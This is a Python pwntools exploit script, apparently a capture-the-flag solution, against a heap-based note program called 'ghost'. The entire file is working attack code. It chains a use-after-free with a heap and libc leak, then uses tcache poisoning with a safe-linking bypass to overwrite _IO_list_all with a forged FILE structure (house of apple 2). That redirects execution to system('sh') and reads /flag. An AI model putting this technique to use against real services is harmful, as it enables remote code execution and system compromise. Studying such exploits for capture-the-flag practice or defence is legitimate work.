#!/usr/bin/env python3
import sys
import time

from pwn import *

context.arch = 'amd64'
libc = ELF('./libc.so.6', checksec=False)
p = remote(sys.argv[1], int(sys.argv[2])) if args.REMOTE else process('./ghost')


def menu():
    p.recvuntil(b'> ')


def add(i, size, data, title=b'n'):
    p.sendline(b'1')
    time.sleep(0.05)
    p.sendline(str(i).encode())
    p.recvuntil('标题: '.encode())
    p.sendline(title)
    p.recvuntil('大小: '.encode())
    p.sendline(str(size).encode())
    p.recvuntil('内容: '.encode())
    p.send(data)
    menu()


def dele(i):
    p.sendline(b'2')
    time.sleep(0.05)
    p.sendline(str(i).encode())
    menu()


def show(i, n):
    p.sendline(b'3')
    time.sleep(0.05)
    p.sendline(str(i).encode())
    p.recvuntil('长度: '.encode())
    p.recvline()
    data = p.recvn(n)
    p.recvline()
    menu()
    return data


def edit(i, data):
    p.sendline(b'4')
    time.sleep(0.05)
    p.sendline(str(i).encode())
    time.sleep(0.05)
    p.send(data)
    menu()


def dup(a, b):
    p.sendline(b'6')
    time.sleep(0.05)
    p.sendline(str(a).encode())
    p.recvuntil('目标槽位: '.encode())
    p.sendline(str(b).encode())
    menu()


p.recvuntil(b'LADD')
menu()

# 复制一份、删掉副本，原槽位留下野指针
add(0, 0x20, b'A' * 0x20, b'a')
add(1, 0x20, b'B' * 0x20, b'b')
dup(0, 2)
dele(2)
dup(1, 3)
dele(3)

mangled = u64(show(0, 0x20)[:8])
u0 = u64(show(1, 0x20)[:8]) ^ mangled
u1 = u0 + 0x30

# 伪造结构用的三块堆，地址先占好
fake_file, fake_wide, fake_vt = u0 + 0x60, u0 + 0x150, u0 + 0x250
add(4, 0xE0, b'F' * 0xE0)
add(5, 0xF8, b'W' * 0xF8)
add(6, 0x80, b'V' * 0x80)

# 8 个 0x110，前 7 个塞满 tcache，第 8 个进 unsorted bin
for i in range(7, 15):
    add(i, 0x100, b'C' * 0x100)
add(15, 0x100, b'guard')
for i in range(7, 14):
    dup(i, 20)
    dele(20)
dup(14, 20)
dele(20)
libc.address = u64(show(14, 0x100)[:8]) - 0x21ACE0

# house of apple 2：假 FILE + 假 wide_data + 假 vtable
f = bytearray(0xE0)
f[0x00:0x08] = b'  sh;\x00\x00\x00'
f[0x28:0x30] = p64(1)
f[0xA0:0xA8] = p64(fake_wide)
f[0xD8:0xE0] = p64(libc.sym['_IO_wfile_jumps'])

w = bytearray(0xF8)
w[0x20:0x28] = p64(1)
w[0xE0:0xE8] = p64(fake_vt)

v = bytearray(0x80)
v[0x68:0x70] = p64(libc.sym['system'])

edit(4, bytes(f))
edit(5, bytes(w))
edit(6, bytes(v))

# tcache poisoning，把 _IO_list_all 换成假 FILE
edit(1, p64(libc.sym['_IO_list_all'] ^ (u1 >> 12)))
add(24, 0x20, b'X' * 0x20)
add(25, 0x20, p64(fake_file) + p64(0) * 3)

p.sendline(b'12')
time.sleep(0.3)
p.sendline(b'cat /flag')
time.sleep(0.5)
print(p.recvrepeat(2).decode(errors='replace'), end='')
